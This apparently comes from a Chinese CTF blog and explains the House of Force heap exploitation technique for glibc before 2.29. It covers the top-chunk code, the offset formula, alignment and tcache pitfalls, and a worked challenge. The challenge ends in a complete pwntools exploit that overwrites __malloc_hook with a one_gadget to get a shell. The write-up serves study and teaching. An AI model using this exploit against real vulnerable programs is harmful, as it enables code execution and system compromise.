+++
date = '2026-12-14T16:00:33+08:00'
draft = false
title = 'House of Force'
tags = ["House of Force","heap","top chunk","glibc"]
categories = ["CTF"]
summary = "House of Force 是 glibc < 2.29 下的经典堆利用技术：通过篡改 top chunk 的 size 为 -1，再用一次超大分配把 top 指针搬到目标地址附近，最终让下一次 malloc 返回目标地址，实现任意地址写"
series = ["House of 系列"]
series_order = 1
+++

## 适用版本与定位

本文讨论的是经典 **House of Force** 利用方法，适用于 **glibc < 2.29**

House of Force 的“命门”在于它依赖一个虚假的、巨大的 top chunk `size`。从 **glibc 2.29** 开始，`_int_malloc` 在 top chunk 处理路径中加入了更严格的一致性检查。当程序尝试用一个 `size` 不合理的 top chunk 进行分配时，会触发：

> `malloc(): corrupted top size`

这条检查直接宣告了经典 House of Force 在 glibc 2.29 及更高版本中不再可行。现代堆利用中，针对 top chunk 的攻击思路演进出其他技术，例如 **House of Tangerine**，它通过更复杂的方式绕过检查，将目标引入 `tcache` 等机制中实现利用

一句话概括 House of Force：

> 篡改 top chunk 的 `size` 为极大值，使 `malloc` 在超大分配后把 top 指针“搬运”到目标地址附近，再通过下一次分配在目标地址返回一块内存，从而实现任意地址写

---

## 前置知识

进行堆分配时，如果所有空闲块都无法满足请求，`malloc` 会从 top chunk 中分割出一块返回给用户。

关键数据结构与宏：

- top chunk 本身也是一个 chunk，有 chunk header；
- 64 位下 chunk header 大小为 `0x10`；
- `chunk2mem(victim)` 返回给用户的指针是 `victim + 0x10`；
- `chunksize(victim)` 会读取 chunk 的 `size` 字段，并屏蔽低 3 位标志位；
- `chunk_at_offset(p, s)` 只是指针加法：`(mchunkptr)((char *)p + s)`，不做边界检查

理解这几点后，House of Force 的核心就很好理解了：**top 指针可以被一次超大分配推到任意位置**

---

## 利用条件

House of Force 通常需要以下条件：

1. 能够以溢出等方式控制 top chunk 的 `size` 字段；
2. 能够较自由地控制堆分配尺寸；
3. 分配次数不能受严格限制；
4. 通常还需要知道当前 top chunk 地址和目标地址；
5. 目标地址最好满足 malloc 返回指针对齐要求，64 位下通常要求 16 字节对齐；
6. 在 glibc 2.26+ 中要注意 `tcache`，在小分配时可能先命中 `tcache`，导致第二次分配不走 top chunk。

其中第 2 点往往最难。CTF 题目经常限制用户可申请的堆块大小范围，使得无法构造 HOF 所需的大小

---

## 漏洞根源：top chunk 分割与检查

当从 top chunk 分配时，glibc 大致会做如下处理：
我在每一步都有标注释

```c
// ======================================
// 一、取出当前 top chunk，并读取它的大小
// ======================================
/* av         : 当前 arena 的状态指针（struct malloc_state *）
 * av->top    : 当前 arena 的 top chunk 的 chunk 头地址
 * victim     : 通用局部变量名，表示“本次候选要被切出去的 chunk”
 *              在这条 top 分配路径下，victim == av->top
 * 对应 House of Force 里的 T：
 *     T = top_chunk_addr = av->top = victim
 */
victim = av->top;
/* chunksize(victim) 读取 victim 的 size 字段，并屏蔽低 3 位标志
 *   size = victim->size & ~0x7
 *
 * 低 3 位分别是：
 *   bit0 PREV_INUSE
 *   bit1 IS_MMAPPED
 *   bit2 NON_MAIN_ARENA
 * 举个例子吧
 * 如果我们在 HOF 中把 top size 写成 0xffffffffffffffff，
 * 这里读出来就是：
 *   size = 0xffffffffffffffff & ~0x7 = 0xfffffffffffffff8
 */
size = chunksize(victim);
// ==========================================
// 二、检查 top chunk 剩余大小是否足够切出 nb
// ==========================================
/* nb  : 本次请求经过 request2size() 转换后的 chunk 总大小
 *        注意 nb 包含 chunk header，不是用户请求的原始字节数
 *
 * MINSIZE : chunk 的最小大小，64 位下通常是 0x20
 *
 * 这段检查的意思是：
 *   当前 top chunk 的大小 size，
 *   必须至少能切掉 nb，并且剩下部分还能构成一个最小 chunk（MINSIZE）
 *
 * 在 HOF 中：
 *   我们通过篡改 top size = -1 使 size 极大，
 *   于是这个无符号比较几乎必然成立，
 *   从而绕过检查，进入下面的分割逻辑。
 */
if ((unsigned long)(size) >= (unsigned long)(nb + MINSIZE)) {
    /* remainder_size : 切走 nb 之后，top chunk 剩余部分的大小
     * 正常情况下 remainder_size 是正数；
     * 在 HOF 中因为 size 极大，remainder_size 也仍然极大，
     * 所以下一次小分配仍能通过上面的 size >= nb + MINSIZE 检查
     */
    remainder_size = size - nb;
    /* chunk_at_offset(p, s) 只是指针加法：
     *     (mchunkptr)((char *)p + s)
     * remainder : 切走 nb 后，剩下部分的 chunk 头地址
     *
     * 在 HOF 中：
     *   victim = T
     *   nb = target - T - 0x10
     *   remainder = T + nb = target - 0x10
     * 这就是“把 top 指针搬到目标附近”的关键一步
     */
    remainder = chunk_at_offset(victim, nb);
    /* 更新 arena 的 top 指针：
     *     旧 top = victim
     *     新 top = remainder = victim + nb
     *
     * 在 HOF 中：
     *     av->top = target - 0x10
     *
     * 注意这里只是把 top 指针改掉，并没有真的检查 remainder 是否在合法的堆范围内，
     * 这正是 HOF 能实现任意地址搬运的根本原因
     */
    av->top = remainder;
    /* set_head(p, s) 等价于 p->size = s
     *
     * 这里把 victim（被切出去的那块）标记为已分配：
     *
     *   nb | PREV_INUSE
     *     | (av != &main_arena ? NON_MAIN_ARENA : 0)
     *
     * 即：
     *   - size 字段设为 nb
     *   - 保留 PREV_INUSE 标志（bit0 = 1）
     *   - 如果当前不是主 arena，再设置 NON_MAIN_ARENA 标志
     *
     * 这样 victim 就被正式标记为“已分配 chunk”，
     * 稍后会通过 chunk2mem(victim) 返回给用户
     */
    set_head(victim, nb | PREV_INUSE |
             (av != &main_arena ? NON_MAIN_ARENA : 0));
    /* 把 remainder（新的 top chunk）的大小设置为 remainder_size
     * remainder_size | PREV_INUSE 即：
     *   - size 字段设为 remainder_size
     *   - 设置 PREV_INUSE 标志
     *
     * 在 HOF 中：
     *   remainder_size = size - nb 仍然极大，
     *   所以新的 top chunk 在下次分配时仍能通过大小检查。
     */
    set_head(remainder, remainder_size | PREV_INUSE);
    /* 调试检查：确认 victim 确实是一个已分配出去的 chunk
     * 一般只在 debug 编译或 check 开启时起作用，
     * 在正常利用过程中不影响 HOF 的成功。
     */
    check_malloced_chunk(av, victim, nb);
    /* chunk2mem(victim) : 把 chunk 头地址转换为用户数据区地址
     *
     * 64 位下：
     *     chunk2mem(p) = (void *)((char *)p + 0x10)
     *
     * 所以返回给用户的指针 p = victim + 0x10
     *
     * 注意：
     *   第一次“邪恶分配”时，victim = T，
     *   返回的 p = T + 0x10，并不是 target
     *
     *   第二次分配时，victim = 新 top = target - 0x10，
     *   返回的 p = (target - 0x10) + 0x10 = target，
     *   这才精确落到目标地址。
     */
    void *p = chunk2mem(victim);
    /* 可选的扰动/填充操作，某些编译配置下会往用户区写随机字节。
     * 一般不影响 HOF 逻辑。
     */
    alloc_perturb(p, bytes);
    /* 返回用户指针 */
    return p;
}
```

这里的关键验证是：

```c
(unsigned long)(size) >= (unsigned long)(nb + MINSIZE)
```

如果把 top chunk 的 `size` 改成 `-1`，即：

```c
*(size_t *)(top_chunk + 0x8) = 0xffffffffffffffff;
```

由于 `chunksize` 会屏蔽低 3 位，实际得到：

```c
size = 0xfffffffffffffff8;
```

在无符号比较下，这个值几乎必然大于 `nb + MINSIZE`，因此验证可以通过。

随后：

```c
remainder = chunk_at_offset(victim, nb);
av->top = remainder;
```

`av->top` 被更新为 `old_top + nb`。只要我们控制 `nb`，就能让 top 指针移动到目标地址附近。这就是 House of Force 的本质。

与此同时，新 top 的 `size` 会被设置为：

```c
remainder_size = size - nb;
set_head(remainder, remainder_size | PREV_INUSE);
```

因为原来的 `size` 极大，所以 `remainder_size` 通常仍然很大，下一次小分配仍能通过检查。

---

## 核心公式

### `nb` 到底怎么算

这是最容易混淆的地方：**公式算出来的是 `nb`，也就是从 top chunk 切走的 chunk 总大小，而不是直接传给 `malloc` 的字节数**

设：

- `T`：当前 top chunk 的 **chunk 头地址**，即 `av->top`；
- `target`：希望下一次 `malloc` 返回给用户的指针；
- `nb`：本次从 top chunk 切走的 chunk 总大小，也就是 `request2size(req)` 之后的值；
- `req`：实际传给 `malloc` 的用户请求大小。

第一次从 top 分配时，`victim = T`，分割后：

```c
new_top = T + nb;
```

下一次 `malloc` 从新 top 分配时，返回给用户的指针是：

```c
chunk2mem(new_top) = new_top + 0x10;
```

要让下一次分配返回的用户指针正好等于 `target`，需要：

```c
new_top + 0x10 = target
T + nb + 0x10 = target
nb = target - T - 0x10
```

所以核心公式应写成：

```c
nb = target - top_chunk_addr - 0x10;
```

这里的 `0x10` 是 64 位下 chunk header 的大小，用来抵消 `chunk2mem` 的偏移。32 位下 chunk header 通常为 `0x8`，公式相应调整

### `malloc` 参数怎么反推

`malloc(req)` 内部会先通过 `request2size(req)` 得到 `nb`。64 位下近似为：

```c
nb = (req + 0x17) & ~0xf;   // 最小为 MINSIZE，通常 0x20
```

如果 `req` 是 16 字节对齐且 `nb >= MINSIZE`，则通常有：

```c
nb = req + 0x10;
```

因此实际请求大小可以取：

```c
req = nb - 0x10;
```

但更稳妥的写法是：先算出目标 `nb`，再构造一个 `req` 使得 `request2size(req) == nb`，不要无条件把 `evil_size` 直接当作 `malloc` 参数。

伪代码：

```c
uint64_t T = top_chunk_addr;          // top chunk 头地址
uint64_t target = target_addr;        // 希望 malloc 返回的用户指针
uint64_t nb = target - T - 0x10;      // 本次要切走的 chunk 总大小
uint64_t req = nb - 0x10;             // 64 位且 nb 对齐时的常见反推

*(uint64_t *)(T + 0x8) = 0xffffffffffffffff; // 篡改 top size

malloc(req);       // 第一次：搬运 top，返回值不是目标
char *p = malloc(0x10); // 第二次：p 应等于 target
```

注意：第一次 `malloc(req)` 的返回值通常不是 `target`，它的作用是**把 top 指针搬到 `target - 0x10`**。第二次小分配才返回 `target`

---

## 利用步骤

一次完整的 House of Force 攻击通常如下：

### 步骤 1：泄露或计算 top chunk 地址

需要得到当前 top chunk 的 chunk 头地址 `T`。它可能是：

```c
T = heap_base + top_offset;
```

注意不要和 top chunk 的用户数据区地址混淆

### 步骤 2：选择目标地址

目标地址 `target` 是希望 `malloc` 返回的用户指针。例如希望写入 `__malloc_hook`，则可令：

```c
target = __malloc_hook;
```

但要注意对齐：64 位下 `malloc` 返回的指针通常按 16 字节对齐。如果目标字段不是 16 字节对齐，应取附近的对齐地址，再通过偏移写入

### 步骤 3：篡改 top chunk size

将 top chunk 的 `size` 字段覆盖为极大值，例如：

```c
*(uint64_t *)(T + 0x8) = 0xffffffffffffffff;
```

### 步骤 4：执行“邪恶分配”

计算：

```c
nb = target - T - 0x10;
req = nb - 0x10;  // 64 位且 nb 对齐时
malloc(req);
```

这次分配会把 top 指针更新为：

```c
new_top = T + nb = target - 0x10;
```

### 步骤 5：目标分配

紧接着执行一次小分配，例如：

```c
char *p = malloc(0x10);
```

此时从 `new_top = target - 0x10` 切出 chunk，返回给用户的指针为：

```c
chunk2mem(new_top) = new_top + 0x10 = target;
```

于是 `p == target`，攻击者获得对目标地址的读写能力

---

## 为什么第二次分配能落到目标地址

再完整走一遍指针变化：

```c
old_top = T;
nb = target - T - 0x10;

new_top = old_top + nb
        = T + (target - T - 0x10)
        = target - 0x10;

第二次 malloc 返回：
p = chunk2mem(new_top)
  = new_top + 0x10
  = target;
```

这就是公式 `nb = target - top_chunk_addr - 0x10` 的来历。`0x10` 是为了抵消 chunk header，让“用户指针”而不是“chunk 头”落在目标上。

---

## 目标地址不是 16 字节对齐怎么办

目标地址不是 16 字节对齐时，**不能让 `malloc` 直接返回 `target`**，因为 64 位 glibc 下 `malloc` 返回的用户指针天然是 16 字节对齐的：

```c
chunk2mem(victim) = victim + 0x10
```

而 `victim` 是 chunk 头，chunk 大小按 16 字节对齐，所以 `victim` 和 `chunk2mem(victim)` 都按 16 字节对齐。你没办法通过正常路径让 `malloc` 返回一个非对齐地址。

实际做法是：**让 `malloc` 返回到 `target` 向下对齐的那个 16 字节地址，再用偏移写目标字段。**

### 1. 公式调整

设：

```c
aligned = target & ~0xf;    // 向下对齐到 16 字节
off     = target - aligned; // 0 <= off <= 15
```

然后让第二次 `malloc` 返回 `aligned`：

```c
nb = aligned - top_chunk_addr - 0x10;
```

第一次邪恶分配把 top 搬到 `aligned - 0x10`，第二次 `malloc(0x10)` 返回 `aligned`。

之后写目标字段时，加偏移 `off`：

```c
payload = b'\x00' * off + p64(value);
edit(idx, payload);
```

完整伪代码：

```c
uint64_t aligned = target & ~0xf;
uint64_t off     = target - aligned;

uint64_t nb  = aligned - top_chunk_addr - 0x10;
uint64_t req = nb - 0x10;

*(uint64_t *)(top_chunk_addr + 0x8) = 0xffffffffffffffff;

malloc(req);                 // 搬运 top 到 aligned - 0x10
char *p = malloc(0x10);      // p == aligned

memcpy(p + off, &value, 8);  // 实际写到 target
```

### 2. 举例：`__malloc_hook` 非对齐的情况

假设：

```c
malloc_hook = libc_base + 0x3ebc30;
```

如果 `malloc_hook` 本身已经是 16 字节对齐：

```c
aligned = malloc_hook;   // off = 0
```

如果 `malloc_hook` 是 `0x...c38` 这种 8 字节对齐但非 16 字节对齐的：

```c
target  = 0x...c38;
aligned = 0x...c30;      // 向下对齐
off     = 0x8;
```

那么：

```c
nb = aligned - top_chunk_addr - 0x10;
malloc(nb - 0x10);       // top 搬到 aligned - 0x10
char *p = malloc(0x10);  // p == aligned
```

写入时：

```c
payload = b'\x00' * 0x8 + p64(one_gadget);
edit(idx, payload);
```

这样 `one_gadget` 会精确写到 `aligned + 0x8 = target`。

### 3. 注意 `off` 的可写范围

因为 `p == aligned`，你能控制的用户区是：

```text
[aligned, aligned + chunk_size - 0x10)
```

如果第二次分配的是 `malloc(0x10)`，实际 chunk 大小 `nb = 0x20`，用户可用空间只有 `0x10` 字节，即：

```text
[aligned, aligned + 0x10)
```

所以 `off` 最多是 `0x8`，否则 `off + 8` 会超过 `0x10`，写越界。

如果 `off > 0x8`，需要第二次请求更大的 chunk，例如：

```c
malloc(0x20);  // 用户区 0x20，off 最大 0x18
```

或者：

```c
malloc(0x30);  // 用户区 0x30，off 最大 0x28
```

一般写成：

```c
size_t need = off + 8;
size_t req2 = (need + 0x17) & ~0xf;  // 保证 chunk 用户区 >= need
malloc(req2);
```


### 4. 更常见的场景：`off` 只能是 0 或 8

因为目标字段通常是指针（8 字节），而 `aligned` 是 16 字节对齐，所以：

```text
off = 0  ：target 本身 16 字节对齐
off = 8  ：target = aligned + 8，8 字节对齐
```

这两种最常见。`off` 为其他值（比如 4）时，`p64` 写入会跨过 `target`，往往需要拆成两次写，或者换个目标字段。

可以这样记忆：

```text
1. aligned = target & ~0xf
2. off     = target - aligned
3. nb      = aligned - top_chunk_addr - 0x10
4. malloc(nb - 0x10)          // top 搬到 aligned - 0x10
5. p = malloc(size >= off+8)  // p == aligned
6. 在 p + off 处写入目标值
```

---

## 注意事项与常见坑

1. **`evil_size` 严格来说是 `nb`，不是 `malloc` 参数**  
   实际传给 `malloc` 的是 `req`，需要通过 `request2size(req)` 反推。

2. **`top_chunk_addr` 是 chunk 头地址，不是用户数据地址**  
   不要把 `chunk2mem(top)` 当成公式里的 `T`

3. **第一次分配不返回目标地址**  
   第一次 `malloc` 只是把 top 搬到 `target - 0x10`，第二次小分配才返回 `target`

4. **目标地址要注意对齐**  
   64 位下 malloc 返回指针通常 16 字节对齐。若目标字段非对齐，应取对齐地址后按偏移写

5. **注意 tcache / fastbin 截胡**  
   glibc 2.26+ 引入 tcache 后，第二次小分配如果命中了 tcache 中对应大小的空闲块，就不会从 top chunk 分配，HOF 会失败。实际利用时要确保对应 bin 为空，或选择合适大小避开

6. **注意 mmap / sysmalloc 路径**  
   过大请求在不同 glibc 版本和题目环境下可能进入 `sysmalloc`/`mmap` 路径。调试时应在 `_int_malloc` 的 top 分支下断点，确认请求确实走了 top chunk 分割

7. **glibc 2.29+ 不可用**  
   从 2.29 开始，top chunk 的巨大 `size` 会触发 `malloc(): corrupted top size`，经典 HOF 失效

8. **`__malloc_hook` 在 glibc 2.34 中已移除**  
   不过经典 HOF 适用版本在 2.29 之前，通常仍可使用 `__malloc_hook`、GOT 等目标

---

## 总结

House of Force 的利用链很短，但计算细节容易出错。核心是：

```c
nb = target - top_chunk_addr - 0x10;
```

其中 `0x10` 用于抵消 64 位下 chunk header，使第二次 `malloc` 返回的**用户指针**正好落在 `target`。实际写 exp 时，要区分 `nb` 和 `malloc` 参数 `req`，并注意目标地址对齐、tcache 截胡以及 glibc 版本限制。

## 例题

只讲理论并不能保证实战能打出来，所以这里我用AI生成了一道例题，将就看一下吧，过一遍使用方法，重在理解

### 一、题目环境

```text
Arch:     amd64-64-little
RELRO:    Partial RELRO
Stack:    Canary found
NX:       NX enabled
PIE:      No PIE
libc:     glibc 2.27
```

已知泄露（假设题目通过 show 或其他方式给出）：

```text
heap_base = 0x555555559000
libc_base = 0x7f8a3c000000
```

libc 偏移：

```text
__malloc_hook = libc_base + 0x3ebc30 = 0x7f8a3c3ebc30
one_gadget    = libc_base + 0x4f322  = 0x7f8a3c04f322
```

目标：**覆写 `__malloc_hook` 为 `one_gadget`，再触发一次 `malloc`。**

---

### 二、程序核心逻辑

```c
char *chunks[16];
int cnt = 0;

void add() {
    long size;
    printf("size: ");
    scanf("%ld", &size);
    chunks[cnt] = malloc(size);
    printf("data: ");
    read(0, chunks[cnt], 0x10);   // 固定读 0x10 字节
    cnt++;
}

void edit() {
    int idx;
    printf("idx: ");
    scanf("%d", &idx);
    printf("data: ");
    read(0, chunks[idx], 0x100);  // 固定读 0x100 字节，可溢出
}
```

关键点：

- `add` 的 `size` 用 `long` 读，**允许传入极大值**——这是 HOF 的前提；
- `edit` 固定读 `0x100` 字节，**可以溢出到 top chunk 的 size 字段**；
- `add` 的 `read` 固定读 `0x10` 字节，所以 `add(0x10)` 时正好能把 `0x10` 字节写到返回的用户指针处——这就是最后写 `one_gadget` 的机会。

---

### 三、关键地址表（先记住这 6 个）

```text
初始 top chunk 头地址        0x555555559000
第一次 add(0x20) 后 top      0x555555559030
chunk 0 用户区               0x555555559010
top chunk size 字段          0x555555559038
__malloc_hook               0x7f8a3c3ebc30
one_gadget                  0x7f8a3c04f322
```

---

### 四、第一步：add(0x20)，建立溢出点

```text
malloc(0x20)
  request2size(0x20) = (0x20 + 0x17) & ~0xf = 0x30
  victim    = av->top = 0x555555559000
  remainder = 0x555555559000 + 0x30 = 0x555555559030   ← 新 top
  av->top   = 0x555555559030
  返回用户指针 = chunk2mem(victim) = 0x555555559010
```

此时内存：

```text
0x555555559000  chunk 0 header
0x555555559010  chunk 0 用户区（0x20 字节）
0x555555559030  top chunk header        ← 新 top
0x555555559038  top chunk size 字段
```

---

### 五、第二步：edit(0)，篡改 top size = -1

`edit(0)` 从 `chunks[0] = 0x555555559010` 开始写 `0x100` 字节。要覆盖到 top size 字段，需要偏移：

```text
top size 字段地址 - chunk 0 用户区地址
= 0x555555559038 - 0x555555559010
= 0x28
```

所以 payload 布局：

```text
偏移 0x00 ~ 0x1f : chunk 0 用户数据       ← 填 'A'*0x20
偏移 0x20 ~ 0x27 : top chunk prev_size    ← 填 p64(0)
偏移 0x28 ~ 0x2f : top chunk size 字段    ← 填 p64(0xffffffffffffffff)
偏移 0x30 ~ 0xff : 溢出到 top 用户区，填 'B'
```

```python
payload  = b'A' * 0x20
payload += p64(0)
payload += p64(0xffffffffffffffff)
payload += b'B' * (0x100 - 0x30)
```

写入后，`chunksize(top)` 读出来是：

```text
0xffffffffffffffff & ~0x7 = 0xfffffffffffffff8
```

这个值极大，`size >= nb + MINSIZE` 必然成立——**HOF 的检查被绕过**。

---

### 六、第三步：算 nb 和 req

核心公式再写一遍：

```text
nb = target - top - 0x10
```

代入：

```text
top    = 0x555555559030
target = 0x7f8a3c3ebc30

nb = 0x7f8a3c3ebc30 - 0x555555559030 - 0x10
   = 0x2a34e6e92c00 - 0x10
   = 0x2a34e6e92bf0
```

验证 `nb`：

```text
nb % 0x10 == 0                      ✓
nb >= MINSIZE (0x20)                ✓
nb 极大，无符号比较下能通过检查       ✓
```

反推 `malloc` 参数：

```text
request2size(req) = (req + 0x17) & ~0xf
令 request2size(req) = nb = 0x2a34e6e92bf0
则 req = nb - 0x10 = 0x2a34e6e92be0
```

验证：

```text
(0x2a34e6e92be0 + 0x17) & ~0xf
= 0x2a34e6e92bf7 & ~0xf
= 0x2a34e6e92bf0 == nb   ✓
```

---

### 七、第四步：add(req)，搬运 top

```text
malloc(0x2a34e6e92be0)
  request2size = 0x2a34e6e92bf0 = nb
  victim    = av->top = 0x555555559030
  size      = chunksize(victim) = 0xfffffffffffffff8
  检查 size >= nb + MINSIZE        ✓
  remainder = 0x555555559030 + 0x2a34e6e92bf0
            = 0x7f8a3c3ebc20       ← 新 top
  av->top   = 0x7f8a3c3ebc20
  返回用户指针 = 0x555555559040（这个值我们不用）
```

验证新 top：

```text
0x555555559030 + 0x2a34e6e92bf0
= 0x7f8a3c3ebc20
= target - 0x10    ✓
```

注意：**第一次 add(req) 返回的指针不是 target，只是用来把 top 搬过去。**

---

### 八、第五步：add(0x10)，返回 __malloc_hook

```text
malloc(0x10)
  request2size(0x10) = 0x20
  victim    = av->top = 0x7f8a3c3ebc20
  size      = chunksize(victim) = 剩下的极大值
  检查 size >= 0x20 + 0x20         ✓
  remainder = 0x7f8a3c3ebc20 + 0x20 = 0x7f8a3c3ebc40   ← 新 top
  av->top   = 0x7f8a3c3ebc40
  返回用户指针 = chunk2mem(0x7f8a3c3ebc20)
            = 0x7f8a3c3ebc20 + 0x10
            = 0x7f8a3c3ebc30
            = __malloc_hook        ✓✓✓
```

这一步就是 HOF 的“命中”：**第二次小分配返回的指针精确等于目标地址。**

而 `add` 的 `read(0, ptr, 0x10)` 正好会往 `__malloc_hook` 写 `0x10` 字节，直接发 `p64(one_gadget) + p64(0)` 即可。

---

### 九、第六步：触发

再调一次 `add(0x10)`，`malloc` 会先检查 `__malloc_hook`，非空则调用：

```text
__malloc_hook(0x10, caller) → one_gadget
```

约束满足就拿到 shell。

---

### 十、完整 EXP

```python
from pwn import *

io = remote('127.0.0.1', 9999)
# io = process('./hof_demo')

# ---------- 已知泄露 ----------
heap_base = 0x555555559000
libc_base = 0x7f8a3c000000

malloc_hook = libc_base + 0x3ebc30
one_gadget  = libc_base + 0x4f322

# ---------- Step 1: add(0x20) ----------
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'size: ', b'32')
io.sendlineafter(b'data: ', b'A' * 0x10)

# ---------- Step 2: edit(0) 篡改 top size ----------
payload  = b'A' * 0x20
payload += p64(0)
payload += p64(0xffffffffffffffff)
payload += b'B' * (0x100 - 0x30)

io.sendlineafter(b'> ', b'2')
io.sendlineafter(b'idx: ', b'0')
io.send(payload)

# ---------- Step 3: 计算 nb / req ----------
top = heap_base + 0x30                 # 0x555555559030
nb  = malloc_hook - top - 0x10         # 0x2a34e6e92bf0
req = nb - 0x10                        # 0x2a34e6e92be0

# ---------- Step 4: 邪恶分配，搬运 top ----------
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'size: ', str(req).encode())
io.sendlineafter(b'data: ', b'X' * 0x10)

# ---------- Step 5: 目标分配，返回 __malloc_hook ----------
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'size: ', b'16')
io.sendlineafter(b'data: ', p64(one_gadget) + p64(0))

# ---------- Step 6: 触发 ----------
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'size: ', b'16')
io.sendlineafter(b'data: ', b'Y' * 0x10)

io.interactive()
```

---

### 十一、最容易错的三个地方

#### 1. 偏移 `0x28` 是怎么来的

```text
top size 字段 = top header + 0x8
             = 0x555555559030 + 0x8
             = 0x555555559038

chunk 0 用户区起点 = 0x555555559010

偏移 = 0x555555559038 - 0x555555559010 = 0x28
```

不是 `0x20`，因为中间还隔着 top 的 `prev_size`（8 字节）。

#### 2. `nb` 和 `req` 不是同一个东西

```text
nb  = target - top - 0x10      ← 从 top 切走的 chunk 总大小
req = nb - 0x10                ← 传给 malloc 的字节数
```

`request2size(req) == nb` 才是真正的关系。直接 `malloc(nb)` 会多切 `0x10` 字节，导致新 top 落在 `target - 0x20`，第二次分配返回 `target - 0x10`，**打偏**。

#### 3. 第一次分配不返回 target

```text
第一次 add(req)：返回 0x555555559040（老的 top 用户区），
                 作用只是把 av->top 从 0x555555559030 搬到 0x7f8a3c3ebc20。

第二次 add(0x10)：从 0x7f8a3c3ebc20 切出 0x20，
                  返回 chunk2mem(0x7f8a3c3ebc20) = 0x7f8a3c3ebc30 = __malloc_hook。
```

很多人第一次写 HOF 会把 `malloc(req)` 的返回值当成目标，结果写偏。

---

### 十二、复盘

```text
1. add(0x20)                         → 建立溢出点
2. edit(0, 'A'*0x28 + p64(-1))       → 篡改 top size
3. nb = target - top - 0x10          → 算切走多少
4. add(nb - 0x10)                    → 搬运 top 到 target - 0x10
5. add(0x10)                         → 返回 target
6. 写 one_gadget，再 add 触发
```

把这六步和上面的数字对一遍，House of Force 就真正理解了


